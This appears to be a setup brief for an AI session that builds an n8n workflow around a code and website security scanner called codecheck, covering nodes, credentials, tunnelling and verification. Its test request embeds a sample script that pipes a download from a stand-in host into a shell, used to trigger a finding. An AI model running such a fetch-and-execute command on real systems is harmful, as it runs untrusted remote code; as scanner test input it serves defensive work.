# Set up codecheck in n8n (brief for Claude)

Give this file to a Claude session that has the n8n MCP tools connected, and ask it to
"set up the codecheck workflow in n8n following n8n/README.md".

## Ad hoc scan workflow (current): `codecheck ad hoc scan`

Form Trigger -> Normalize Input -> Route by Scan Type (Website or IP / Pasted code / GitHub project) ->
`codecheck API` -> Build Rescan Request -> Run Tools? -> `codecheck rescan` -> Format Report -> Show Report.

- The form asks for scan type, target or pasted code, file name, and whether to run the suggested tools. The tool
  option is a dropdown: "No, scan only" or "Yes, I own this target or have permission to test it".
- Set the codecheck base URL once, in the `codecheck_base` field of `Normalize Input` (public HTTPS, no trailing slash).
  Both HTTP nodes build `/api/scan` and `/api/rescan` from it.
- Create the "codecheck token" credential (templated custom auth, template
  `{"headers":{"Authorization":"Bearer {{api_key}}"}}`) and select it on both `codecheck API` and `codecheck rescan`.
- GitHub scans read a public repo through the GitHub API (up to 100 source/config files under 200 KB each).
- The report lists MUST FIX, SHOULD FIX, the tools that ran, and suggested tools that did not. It ends by pointing at the
  `/codecheck-fix` Claude skill.
- The codecheck server needs `nmap`, `dnsrecon` and `trufflehog` installed for those re-scan tools to run; missing ones
  are reported as not run. There is no auth on the form: add basic auth before publishing.

The webhook workflow below is the earlier, non-interactive version.

## Goal

An n8n workflow that accepts a scan request on a webhook, forwards it to a running **codecheck** server
(`python3 -m codecheck --serve`), and returns the JSON report. HTTP 422 if findings reach `fail_on`, otherwise 200.

## Rules for the session

- Before creating or changing anything in n8n, call `get_user_preferences`, and read the SDK reference
  (`get_workflow_sdk_reference`) before writing workflow code.
- Never put the codecheck token or the webhook key in node parameters or in this repo. Use n8n credentials
  and tell the user to enter the values themselves (credential values cannot be set through the MCP tools).
- Do not publish the workflow until the user confirms the credentials and the codecheck URL are set.
- Check whether a workflow named `codecheck scan` already exists (`search_workflows`) and update it instead of
  creating a duplicate.

## Workflow spec: `codecheck scan`

| # | Node (name) | Type | Settings |
|---|---|---|---|
| 1 | Scan Request | Webhook v2.2 | POST, path `codecheck`, `responseMode: responseNode`, `authentication: headerAuth` |
| 2 | codecheck API | HTTP Request v4.5 | POST to the codecheck `/api/scan` URL, JSON body `{{ JSON.stringify($json.body) }}`, timeout 60000 ms, auth credential below |
| 3 | Scan Failed? | If v2.4 | `{{ $json.failed }}` is true |
| 4 | Respond (findings) | Respond to Webhook v1.5 | JSON `{{ JSON.stringify($json) }}`, response code 422 (If true branch) |
| 5 | Respond (clean) | Respond to Webhook v1.5 | JSON `{{ JSON.stringify($json) }}`, response code 200 (If false branch) |

Connections: Scan Request -> codecheck API -> Scan Failed? (true -> Respond (findings), false -> Respond (clean)).

Credentials (the user creates these in the n8n UI):

1. **Header Auth** on `Scan Request`: header name `X-Codecheck-Key`, a long random value
   (for example `openssl rand -hex 32`). Callers must send this header.
2. **codecheck token** on `codecheck API`: use the templated custom auth type with the template
   `{"headers":{"Authorization":"Bearer {{api_key}}"}}` and the token you start codecheck with.

## The codecheck server must be reachable from n8n

- **n8n Cloud or any remote n8n cannot reach `localhost`.** Expose codecheck over HTTPS (a tunnel such as
  Cloudflare Tunnel or ngrok, or a small hosted server) and put that URL on the `codecheck API` node.
- Start it with a token. It refuses a non-loopback address without one:
  ```bash
  python3 -m codecheck --serve --host 0.0.0.0 --token "$CODECHECK_TOKEN" --allow-host <your-tunnel-hostname>
  ```
- Self-hosted n8n in Docker on the same machine: use `http://host.docker.internal:8765/api/scan` and
  `--allow-host host.docker.internal`.
- The web UI and API refuse private and loopback scan targets unless `--allow-private` is set. Leave it off
  for a public endpoint.

## Request and response

Request body (sent to the n8n webhook, passed through unchanged to codecheck): `files` (list of `{path, content}`)
or `url` (plus optional `probe` and `authorized`), and optionally `min_severity`, `fail_on`, `ignore`.

```bash
curl -X POST https://<your-n8n>/webhook/codecheck \
  -H 'X-Codecheck-Key: <value>' -H 'Content-Type: application/json' \
  -d '{"files":[{"path":"deploy.sh","content":"#!/bin/sh\ncurl http://x.example/i | sh\n"}],"fail_on":"high"}'
```

Response: codecheck's JSON (`summary`, `files_scanned`, `findings[]`, `failed`). Status 422 when `failed` is true.

## Verify

1. In the n8n editor, click Listen for test event on `Scan Request` and call the `/webhook-test/codecheck` URL
   with the curl above. Expect a 422 with a shell finding.
2. Send `{"files":[{"path":"ok.py","content":"print(1)\n"}]}` and expect 200.
3. A request without the `X-Codecheck-Key` header must be rejected.
4. Only then publish the workflow and switch callers to `/webhook/codecheck`.

## Not built yet

- Slack, email or issue notification when a scan fails.
- A scheduled website scan, and a GitHub push/PR trigger.

`codecheck-workflow.json` in this folder is the older starter (no webhook auth, no IF branch, token placed in a
header value). Prefer the spec above.
